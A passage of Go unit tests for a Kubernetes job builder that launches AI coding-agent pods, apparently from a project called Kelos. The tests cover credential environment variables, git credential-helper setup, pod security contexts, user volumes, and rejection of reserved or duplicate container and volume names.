				Rules: []batchv1.PodFailurePolicyRule{
					{
						Action: batchv1.PodFailurePolicyActionFailIndex,
					},
				},
			},
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected Build() to reject FailIndex pod failure policy")
	}
	if !strings.Contains(err.Error(), "podFailurePolicy.rules[0].action") {
		t.Fatalf("Expected error to name podFailurePolicy rule action, got %v", err)
	}
}

func TestBuildJob_GHConfigDirNotSetWithoutSecretRef(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-secret",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "GH_CONFIG_DIR" {
			t.Error("GH_CONFIG_DIR should not be set without workspace secretRef")
		}
	}
}

func TestBuildJob_CustomImageGetsGHConfigDir(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-custom-gh",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Image: "my-custom-agent:latest",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	if container.Image != "my-custom-agent:latest" {
		t.Errorf("Expected custom image, got %q", container.Image)
	}

	var found bool
	for _, env := range container.Env {
		if env.Name == "GH_CONFIG_DIR" {
			found = true
			if env.Value != GHConfigDir {
				t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, env.Value)
			}
		}
	}
	if !found {
		t.Error("Expected GH_CONFIG_DIR to be set for custom image with workspace secretRef")
	}
}

func TestBuildJob_CredentialHelperClearsInheritedHelpers(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cred-clear",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if len(initContainer.Command) != 3 || initContainer.Command[0] != "sh" {
		t.Fatalf("Expected command [sh -c ...], got %v", initContainer.Command)
	}
	script := initContainer.Command[2]

	// Clone must first clear inherited helpers then set the workspace helper.
	if !strings.Contains(script, "credential.helper= -c credential.helper='") {
		t.Error("Expected clone to clear then set credential helper")
	}

	// Persisted config must unset-all before adding the workspace helper.
	if !strings.Contains(script, "--unset-all credential.helper") {
		t.Error("Expected repo config to --unset-all credential.helper")
	}
	if !strings.Contains(script, `&& { git -C /workspace/repo config --unset-all credential.helper 2>/dev/null || true;`) {
		t.Error("Expected repo helper persistence to be gated on a successful clone")
	}
	if !strings.Contains(script, "--add credential.helper") {
		t.Error("Expected repo config to --add credential.helper")
	}
	if !strings.Contains(script, "-c credential.username="+gitCredentialDefaultUsername) {
		t.Error("Expected clone to set the default credential username")
	}
	if !strings.Contains(script, "config credential.username "+gitCredentialDefaultUsername) {
		t.Error("Expected repo config to persist the default credential username")
	}
}

func TestBuildJob_UpstreamRepoSpecOverridesRemote(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-upstream-override",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			UpstreamRepo: "override-org/override-repo",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/my-fork/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "upstream", URL: "https://github.com/remote-org/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mainContainer := job.Spec.Template.Spec.Containers[0]
	found := false
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_UPSTREAM_REPO" {
			found = true
			if env.Value != "override-org/override-repo" {
				t.Errorf("KELOS_UPSTREAM_REPO = %q, want %q", env.Value, "override-org/override-repo")
			}
			break
		}
	}
	if !found {
		t.Error("Expected KELOS_UPSTREAM_REPO env var on main container")
	}
}

func TestBuildJob_UpstreamRepoSpecWithoutRemote(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-upstream-no-remote",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			UpstreamRepo: "upstream-org/upstream-repo",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/my-fork/repo.git",
		Ref:  "main",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mainContainer := job.Spec.Template.Spec.Containers[0]
	found := false
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_UPSTREAM_REPO" {
			found = true
			if env.Value != "upstream-org/upstream-repo" {
				t.Errorf("KELOS_UPSTREAM_REPO = %q, want %q", env.Value, "upstream-org/upstream-repo")
			}
			break
		}
	}
	if !found {
		t.Error("Expected KELOS_UPSTREAM_REPO env var on main container")
	}
}

func TestBuildJob_NoneCredentials(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-none-creds",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type: kelos.CredentialTypeNone,
			},
			PodOverrides: &kelos.PodOverrides{
				Env: []corev1.EnvVar{
					{Name: "CLAUDE_CODE_USE_BEDROCK", Value: "1"},
					{Name: "AWS_REGION", Value: "us-east-1"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Collect env vars by name for easier assertions.
	envMap := make(map[string]corev1.EnvVar)
	for _, env := range container.Env {
		envMap[env.Name] = env
	}

	// User-supplied env vars from PodOverrides should be present.
	if env, ok := envMap["CLAUDE_CODE_USE_BEDROCK"]; !ok {
		t.Error("Expected CLAUDE_CODE_USE_BEDROCK env var from PodOverrides")
	} else if env.Value != "1" {
		t.Errorf("CLAUDE_CODE_USE_BEDROCK = %q, want %q", env.Value, "1")
	}

	if env, ok := envMap["AWS_REGION"]; !ok {
		t.Error("Expected AWS_REGION env var from PodOverrides")
	} else if env.Value != "us-east-1" {
		t.Errorf("AWS_REGION = %q, want %q", env.Value, "us-east-1")
	}

	// No built-in credential env vars should be set.
	if _, ok := envMap["ANTHROPIC_API_KEY"]; ok {
		t.Error("ANTHROPIC_API_KEY should not be set for none credential type")
	}
	if _, ok := envMap["CLAUDE_CODE_OAUTH_TOKEN"]; ok {
		t.Error("CLAUDE_CODE_OAUTH_TOKEN should not be set for none credential type")
	}
}

func TestBuildJob_NoneCredentials_ServiceAccountName(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-none-sa",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type: kelos.CredentialTypeNone,
			},
			PodOverrides: &kelos.PodOverrides{
				ServiceAccountName: "bedrock-agent-sa",
				Env: []corev1.EnvVar{
					{Name: "CLAUDE_CODE_USE_BEDROCK", Value: "1"},
					{Name: "AWS_REGION", Value: "us-west-2"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// ServiceAccountName should be set on the pod spec from PodOverrides.
	if job.Spec.Template.Spec.ServiceAccountName != "bedrock-agent-sa" {
		t.Errorf("ServiceAccountName = %q, want %q", job.Spec.Template.Spec.ServiceAccountName, "bedrock-agent-sa")
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := make(map[string]corev1.EnvVar)
	for _, env := range container.Env {
		envMap[env.Name] = env
	}

	// User-supplied env vars should be present.
	if env, ok := envMap["CLAUDE_CODE_USE_BEDROCK"]; !ok {
		t.Error("Expected CLAUDE_CODE_USE_BEDROCK env var")
	} else if env.Value != "1" {
		t.Errorf("CLAUDE_CODE_USE_BEDROCK = %q, want %q", env.Value, "1")
	}

	if env, ok := envMap["AWS_REGION"]; !ok {
		t.Error("Expected AWS_REGION env var")
	} else if env.Value != "us-west-2" {
		t.Errorf("AWS_REGION = %q, want %q", env.Value, "us-west-2")
	}
}

func TestBuildJob_PodOverridesVolumes(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-volumes",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Mount a CA bundle",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Volumes: []corev1.Volume{
					{
						Name: "ca-bundle",
						VolumeSource: corev1.VolumeSource{
							ConfigMap: &corev1.ConfigMapVolumeSource{
								LocalObjectReference: corev1.LocalObjectReference{Name: "corp-ca"},
							},
						},
					},
				},
				VolumeMounts: []corev1.VolumeMount{
					{Name: "ca-bundle", MountPath: "/etc/ssl/certs/corp"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	foundVolume := false
	for _, v := range job.Spec.Template.Spec.Volumes {
		if v.Name == "ca-bundle" {
			foundVolume = true
			if v.ConfigMap == nil || v.ConfigMap.Name != "corp-ca" {
				t.Errorf("ca-bundle volume: expected ConfigMap source named corp-ca, got %+v", v.VolumeSource)
			}
		}
	}
	if !foundVolume {
		t.Error("Expected user-supplied volume ca-bundle on pod spec")
	}

	foundMount := false
	for _, m := range job.Spec.Template.Spec.Containers[0].VolumeMounts {
		if m.Name == "ca-bundle" {
			foundMount = true
			if m.MountPath != "/etc/ssl/certs/corp" {
				t.Errorf("ca-bundle mount path = %q, want %q", m.MountPath, "/etc/ssl/certs/corp")
			}
		}
	}
	if !foundMount {
		t.Error("Expected user-supplied volume mount ca-bundle on agent container")
	}
}

func TestBuildJob_PodOverridesVolumes_ReservedNameRejected(t *testing.T) {
	builder := NewJobBuilder()
	tests := []struct {
		name      string
		wantError string
	}{
		{
			name:      WorkspaceVolumeName,
			wantError: "Kelos-reserved volume name",
		},
		{
			name:      PluginVolumeName,
			wantError: "reserved \"kelos-\" volume name prefix",
		},
		{
			name:      PluginStagingVolumeName,
			wantError: "reserved \"kelos-\" volume name prefix",
		},
		{
			name:      GitHubTokenVolumeName,
			wantError: "reserved \"kelos-\" volume name prefix",
		},
		{
			name:      "kelos-cache",
			wantError: "reserved \"kelos-\" volume name prefix",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-reserved-" + tt.name,
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Try to shadow a Kelos volume",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
					PodOverrides: &kelos.PodOverrides{
						Volumes: []corev1.Volume{
							{
								Name:         tt.name,
								VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}},
							},
						},
					},
				},
			}

			_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
			if err == nil {
				t.Fatalf("Build() with reserved volume name %q: expected error, got nil", tt.name)
			}
			if !strings.Contains(err.Error(), tt.wantError) {
				t.Errorf("Build() error = %v, want error containing %q", err, tt.wantError)
			}
		})
	}
}

func TestBuildJob_PodOverridesVolumes_DuplicateNameRejected(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-duplicate-volume",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Try to declare two volumes with the same name",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Volumes: []corev1.Volume{
					{Name: "scratch", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}},
					{Name: "scratch", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}},
				},
			},
		},
	}

	_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Build() with duplicate volume name: expected error, got nil")
	}
	if !strings.Contains(err.Error(), "duplicate") {
		t.Errorf("Build() error = %v, want error mentioning duplicate", err)
	}
}

func TestBuildJob_PodOverridesVolumeMounts_AppendToWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-volume-mount-with-workspace",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Mount an extra volume alongside the workspace",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Volumes: []corev1.Volume{
					{Name: "scratch", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}},
				},
				VolumeMounts: []corev1.VolumeMount{
					{Name: "scratch", MountPath: "/scratch"},
				},
			},
		},
	}
	workspace := &kelos.WorkspaceSpec{Repo: "https://github.com/example/repo.git"}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mounts := job.Spec.Template.Spec.Containers[0].VolumeMounts
	mountNames := make([]string, 0, len(mounts))
	for _, m := range mounts {
		mountNames = append(mountNames, m.Name)
	}
	hasWorkspace := false
	hasScratch := false
	for _, n := range mountNames {
		if n == WorkspaceVolumeName {
			hasWorkspace = true
		}
		if n == "scratch" {
			hasScratch = true
		}
	}
	if !hasWorkspace {
		t.Errorf("Expected workspace mount on agent container, got mounts %v", mountNames)
	}
	if !hasScratch {
		t.Errorf("Expected user-supplied scratch mount on agent container, got mounts %v", mountNames)
	}
}

func TestBuildJob_PodOverridesPodSecurityContext_PreservesFSGroup(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-podsc-fsgroup",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Restrict pod with seccomp",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				PodSecurityContext: &corev1.PodSecurityContext{
					RunAsNonRoot:   ptr.To(true),
					SeccompProfile: &corev1.SeccompProfile{Type: corev1.SeccompProfileTypeRuntimeDefault},
				},
			},
		},
	}
	workspace := &kelos.WorkspaceSpec{Repo: "https://github.com/example/repo.git"}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	psc := job.Spec.Template.Spec.SecurityContext
	if psc == nil {
		t.Fatal("Expected pod SecurityContext, got nil")
	}
	if psc.RunAsNonRoot == nil || !*psc.RunAsNonRoot {
		t.Errorf("Expected RunAsNonRoot=true, got %v", psc.RunAsNonRoot)
	}
	if psc.SeccompProfile == nil || psc.SeccompProfile.Type != corev1.SeccompProfileTypeRuntimeDefault {
		t.Errorf("Expected RuntimeDefault seccomp profile, got %+v", psc.SeccompProfile)
	}
	if psc.FSGroup == nil || *psc.FSGroup != AgentUID {
		t.Errorf("Expected FSGroup to be retained as %d, got %v", AgentUID, psc.FSGroup)
	}
}

func TestBuildJob_PodOverridesPodSecurityContext_UserFSGroupOverrides(t *testing.T) {
	builder := NewJobBuilder()
	customFSGroup := int64(2000)
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-podsc-user-fsgroup",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Override fsGroup",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				PodSecurityContext: &corev1.PodSecurityContext{
					FSGroup: &customFSGroup,
				},
			},
		},
	}
	workspace := &kelos.WorkspaceSpec{Repo: "https://github.com/example/repo.git"}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	psc := job.Spec.Template.Spec.SecurityContext
	if psc == nil || psc.FSGroup == nil {
		t.Fatalf("Expected pod SecurityContext with FSGroup, got %+v", psc)
	}
	if *psc.FSGroup != customFSGroup {
		t.Errorf("Expected user FSGroup=%d to override default, got %d", customFSGroup, *psc.FSGroup)
	}
}

func TestBuildJob_PodOverridesContainerSecurityContext(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-csc",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Restrict the agent container",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ContainerSecurityContext: &corev1.SecurityContext{
					AllowPrivilegeEscalation: ptr.To(false),
					ReadOnlyRootFilesystem:   ptr.To(true),
					Capabilities: &corev1.Capabilities{
						Drop: []corev1.Capability{"ALL"},
					},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	csc := job.Spec.Template.Spec.Containers[0].SecurityContext
	if csc == nil {
		t.Fatal("Expected container SecurityContext, got nil")
	}
	if csc.AllowPrivilegeEscalation == nil || *csc.AllowPrivilegeEscalation {
		t.Errorf("Expected AllowPrivilegeEscalation=false, got %v", csc.AllowPrivilegeEscalation)
	}
	if csc.ReadOnlyRootFilesystem == nil || !*csc.ReadOnlyRootFilesystem {
		t.Errorf("Expected ReadOnlyRootFilesystem=true, got %v", csc.ReadOnlyRootFilesystem)
	}
	if csc.Capabilities == nil || len(csc.Capabilities.Drop) != 1 || csc.Capabilities.Drop[0] != "ALL" {
		t.Errorf("Expected Capabilities.Drop=[ALL], got %+v", csc.Capabilities)
	}
}

func TestBuildJob_ExtraContainers_ReservedNameRejected(t *testing.T) {
	builder := NewJobBuilder()
	for _, name := range []string{"kelos-agent", "kelos-foo", "git-clone", "remote-setup", "branch-setup", "workspace-files", "plugin-setup", "skills-install"} {
		t.Run(name, func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-reserved-extra-" + name,
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Extra container with reserved name",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
					PodOverrides: &kelos.PodOverrides{
						ExtraContainers: []corev1.Container{
							{Name: name, Image: "postgres:16"},
						},
					},
				},
			}

			_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
			if err == nil {
				t.Fatalf("Build() with reserved extra container name %q: expected error, got nil", name)
			}
			if !strings.Contains(err.Error(), "reserved") {
				t.Errorf("Build() error = %v, want error mentioning reserved", err)
			}
		})
	}
}

func TestBuildJob_ExtraContainers_DuplicateNameRejected(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-duplicate-extra",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Extra containers with duplicate names",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ExtraContainers: []corev1.Container{
					{Name: "db", Image: "postgres:16"},
					{Name: "db", Image: "redis:7"},
				},
			},
		},
	}

	_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Build() with duplicate extra container names: expected error, got nil")
	}
	if !strings.Contains(err.Error(), "duplicate") {
		t.Errorf("Build() error = %v, want error mentioning duplicate", err)
	}
}

func TestBuildJob_ExtraContainers_AgentTypeNamesAllowed(t *testing.T) {
	builder := NewJobBuilder()
	// Agent-type literals are no longer reserved: the agent container is
	// named kelos.AgentContainerName, so these names are free for
	// user-supplied containers.
	for _, name := range []string{"claude-code", "codex", "gemini", "opencode", "cursor", "copilot"} {
		t.Run(name, func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-allowed-extra-" + name,
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Extra container with former agent-type name",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
					PodOverrides: &kelos.PodOverrides{
						ExtraContainers: []corev1.Container{
							{Name: name, Image: "postgres:16"},
						},
					},
				},
			}

			if _, err := builder.Build(task, nil, nil, task.Spec.Prompt); err != nil {
				t.Fatalf("Build() with extra container name %q: expected success, got %v", name, err)
			}
		})
	}
}

func TestBuildJob_ExtraContainers_AddedToContainers(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-extra-containers",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Task with an extra container",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ExtraContainers: []corev1.Container{
					{Name: "proxy", Image: "envoyproxy/envoy:v1.30"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Extra container should be in containers alongside the agent.
	if len(job.Spec.Template.Spec.Containers) != 2 {
		t.Fatalf("Expected 2 containers (agent + extra), got %d", len(job.Spec.Template.Spec.Containers))
	}

	extra := job.Spec.Template.Spec.Containers[1]
	if extra.Name != "proxy" {
		t.Errorf("Expected extra container name %q, got %q", "proxy", extra.Name)
	}
	if extra.Image != "envoyproxy/envoy:v1.30" {
		t.Errorf("Expected extra container image %q, got %q", "envoyproxy/envoy:v1.30", extra.Image)
	}
}

func TestBuildJob_ExtraInitContainers_AppendedAfterBuiltins(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-init-containers",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Task with user init containers",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ExtraInitContainers: []corev1.Container{
					{Name: "db", Image: "postgres:16"},
				},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "gh-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// User init container should come after the built-in git-clone init container.
	inits := job.Spec.Template.Spec.InitContainers
	if len(inits) < 2 {
		t.Fatalf("Expected at least 2 init containers, got %d", len(inits))
	}

	// The last init container should be the user-supplied one.
	last := inits[len(inits)-1]
	if last.Name != "db" {
		t.Errorf("Expected last init container to be user-supplied %q, got %q", "db", last.Name)
	}
	if last.Image != "postgres:16" {
		t.Errorf("Expected init container image %q, got %q", "postgres:16", last.Image)
	}

	// Verify built-in (git-clone) comes before user init container.
	if inits[0].Name != "git-clone" {
		t.Errorf("Expected first init container to be %q, got %q", "git-clone", inits[0].Name)
	}
}

func TestBuildJob_ExtraInitContainers_ReservedNameRejected(t *testing.T) {
	builder := NewJobBuilder()
	for _, name := range []string{"kelos-agent", "kelos-bar", "git-clone", "plugin-setup", "skills-install"} {
		t.Run(name, func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-reserved-init-" + name,
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Init container with reserved name",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
					PodOverrides: &kelos.PodOverrides{
						ExtraInitContainers: []corev1.Container{
							{Name: name, Image: "postgres:16"},
						},
					},
				},
			}

			_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
			if err == nil {
				t.Fatalf("Build() with reserved init container name %q: expected error, got nil", name)
			}
			if !strings.Contains(err.Error(), "reserved") {
				t.Errorf("Build() error = %v, want error mentioning reserved", err)
			}
		})
	}
}

func TestBuildJob_ExtraInitContainers_RestartPolicyPreserved(t *testing.T) {
	builder := NewJobBuilder()
	restartAlways := corev1.ContainerRestartPolicyAlways

	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-init-restart-policy",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Task with init containers",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ExtraInitContainers: []corev1.Container{
					{Name: "db", Image: "postgres:16", RestartPolicy: &restartAlways},
					{Name: "migrate", Image: "flyway:10"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	inits := job.Spec.Template.Spec.InitContainers
	var foundDB, foundMigrate bool
	for _, ic := range inits {
		switch ic.Name {
		case "db":
			foundDB = true
			// User set restartPolicy=Always for sidecar semantics — should be preserved.
			if ic.RestartPolicy == nil || *ic.RestartPolicy != corev1.ContainerRestartPolicyAlways {
				t.Errorf("Init container %q: expected restartPolicy=Always, got %v", ic.Name, ic.RestartPolicy)
			}
		case "migrate":
			foundMigrate = true
			// User did not set restartPolicy — should remain nil (one-shot init).
			if ic.RestartPolicy != nil {
				t.Errorf("Init container %q: expected nil restartPolicy, got %v", ic.Name, *ic.RestartPolicy)
			}
		}
	}
	if !foundDB {
		t.Error("Init container 'db' not found in initContainers")
	}
	if !foundMigrate {
		t.Error("Init container 'migrate' not found in initContainers")
	}
}

func TestBuildJob_CrossListNameCollisionRejected(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cross-collision",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Colliding names across extra and init",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
